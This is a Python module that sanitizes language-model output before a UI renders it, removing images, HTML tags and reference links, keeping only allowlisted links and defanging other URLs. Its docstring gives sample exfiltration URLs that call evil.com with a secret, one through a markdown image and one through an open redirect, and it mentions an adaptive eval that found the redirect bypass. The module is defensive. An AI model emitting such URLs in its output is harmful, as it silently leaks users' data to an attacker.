"""Deterministic sanitizer for model output rendered in the UI.

Rendering is a sink: a markdown image like ![](https://evil.com/p?d=<secret>)
makes the user's browser exfiltrate data with no click. So model text is
reduced to a tiny safe subset before it is shown:
  - images (markdown or HTML) are removed, always
  - HTML tags are removed
  - markdown links survive only if their domain is allowlisted AND the URL
    carries no embedded URL or userinfo (an allowlisted open redirect such as
    https://acme.com/r?to=https://evil.com/?d=secret would still exfiltrate;
    found by eval/adaptive.py); otherwise the link text stays, URL dropped
  - bare URLs to non-allowlisted domains are defanged (not clickable)
"""
from __future__ import annotations

import re
from dataclasses import dataclass, field

from .provenance import norm_domain

MD_IMAGE = re.compile(r"!\[([^\]]*)\]\(\s*<?([^)\s>]+)>?(?:\s+\"[^\"]*\")?\s*\)")
MD_LINK = re.compile(r"(?<!!)\[([^\]]+)\]\(\s*<?([^)\s>]+)>?(?:\s+\"[^\"]*\")?\s*\)")
MD_REF_DEF = re.compile(r"^\s*\[[^\]]+\]:\s*\S+.*$", re.M)  # [x]: https://... reference definitions
HTML_IMG = re.compile(r"<\s*img\b[^>]*>", re.I)
HTML_TAG = re.compile(r"<\s*/?\s*[a-z][^>]*>", re.I)
BARE_URL = re.compile(r"\b(?:https?|ftp)://[^\s<>()\]]+", re.I)


@dataclass
class SanitizeResult:
    text: str
    removed: list[dict] = field(default_factory=list)

    @property
    def changed(self) -> bool:
        return bool(self.removed)


EMBEDDED_URL = re.compile(r"(?:https?|ftp)(?::|%3a)|//|%2f%2f|\\\\", re.I)


def _allowed(url: str, allow: set[str]) -> bool:
    d = norm_domain(url)
    if not d or not any(d == a or d.endswith("." + a) for a in allow):
        return False
    rest = re.sub(r"^\s*(?:https?:)?//", "", url, flags=re.I)
    netloc, _, tail = rest.partition("/")
    if "@" in netloc or "\\" in netloc:
        return False  # userinfo / backslash tricks: the browser may go elsewhere
    return not EMBEDDED_URL.search("/" + tail if tail else "")


def sanitize_output(text: str, allow_domains: set[str]) -> SanitizeResult:
    removed: list[dict] = []

    def img(m):
        removed.append({"kind": "image", "url": m.group(2), "domain": norm_domain(m.group(2))})
        return f"[image removed: {norm_domain(m.group(2)) or 'unknown'}]"

    def html_img(m):
        src = re.search(r"src\s*=\s*['\"]?([^'\"\s>]+)", m.group(0), re.I)
        url = src.group(1) if src else ""
        removed.append({"kind": "html_image", "url": url, "domain": norm_domain(url)})
        return "[image removed]"

    def link(m):
        label, url = m.group(1), m.group(2)
        if _allowed(url, allow_domains):
            return f"[{label}]({url})"  # drop any title: it can carry an attacker URL (regression_lab)
        removed.append({"kind": "link", "url": url, "domain": norm_domain(url)})
        return f"{label} (link removed: {norm_domain(url) or 'unknown'})"

    def refdef(m):
        removed.append({"kind": "reference_link", "url": m.group(0).strip(), "domain": ""})
        return ""

    def bare(m):
        url = m.group(0)
        if _allowed(url, allow_domains):
            return url
        removed.append({"kind": "bare_url", "url": url, "domain": norm_domain(url)})
        return url.replace("://", "[:]//").replace(".", "[.]")

    out = MD_IMAGE.sub(img, text or "")
    out = HTML_IMG.sub(html_img, out)
    out = MD_LINK.sub(link, out)
    out = MD_REF_DEF.sub(refdef, out)
    stripped = HTML_TAG.findall(out)
    if stripped:
        removed.append({"kind": "html", "url": "", "domain": "", "count": len(stripped)})
        out = HTML_TAG.sub("", out)
    # Bare URLs last, skipping those inside surviving allowlisted markdown links.
    parts = re.split(r"(\[[^\]]+\]\([^)]+\))", out)
    out = "".join(p if p.startswith("[") and "](" in p else BARE_URL.sub(bare, p) for p in parts)
    return SanitizeResult(out, removed)
